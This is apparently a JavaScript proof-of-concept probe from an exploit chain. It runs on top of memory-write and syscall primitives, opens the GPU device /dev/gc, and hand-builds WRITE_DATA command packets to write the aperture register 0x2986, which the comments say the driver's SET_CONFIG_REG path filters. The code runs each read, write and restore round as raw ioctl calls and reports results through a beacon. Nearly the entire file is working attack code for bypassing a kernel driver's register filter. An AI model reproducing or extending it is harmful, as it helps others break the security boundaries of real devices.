// probe326 — program the aperture HIGH register through WRITE_DATA dst_sel=0
// (amdgpu's gfx_v9_0_write_data_to_reg shape: {hdr, ctrl, reg, 0, value}),
// because SET_CONFIG_REG op 0x68 is filtered for 0x2986 (probe320).
//   R1 COPY 0x2986 -> a          (expect 0)
//   R2 WRITE_DATA ds0 0x2986=0x22000, flush, close, COPY 0x2986 -> b
//      b=0x22000 -> aperture programmable via WRITE_DATA
//      b=default -> write filtered as well
//   R3 COPY 0x2985 -> c          engine liveness if the aperture went live
//   R4 restore 0x2986=0 via the same path, then COPY 0x2985 -> d
globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let a = 0, w1 = -2, f1 = -2, c1 = -2, fr1 = -2, b = 0, c = 0, w2 = -2, d = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyframe(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000); // 4-dword NOP absorbs forced dw3
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700); // WRITE_DATA count=3 (5 dwords)
  write32(F + 0x08, 0x00100000); // dst_sel=0 (register), WR_CONFIRM
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { copyframe(0x2986); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyA' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readA' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) {
    regwriteframe(0x2986, 0x22000);
    const calls = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'wrHigh' },
                   { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
                   { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
    copyframe(0x2986);
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyB' });
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readB' });
    calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return calls;
  }
  if (R === 3) { copyframe(0x2985); return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyC' }, { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readC' }, { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) {
    regwriteframe(0x2986, 0);
    const calls = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'wrRestore' },
                   { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'flush' },
                   { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
    copyframe(0x2985);
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copyD' });
    calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'readD' });
    calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return calls;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { a = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 2) {
    w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    f1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    c1 = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
    fr1 = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
    b = Number((u64(ro) >> 8n) & 0xffffffffn);
    return false;
  }
  if (R === 3) { c = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  w2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  d = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P326', `fd=${fd}|a=${h(a)}|wrH=${w1},${f1},${c1},${fr1}|b=${h(b)}|c=${h(c)}|wrR=${w2}|d=${h(d)}|e${e}`);
}
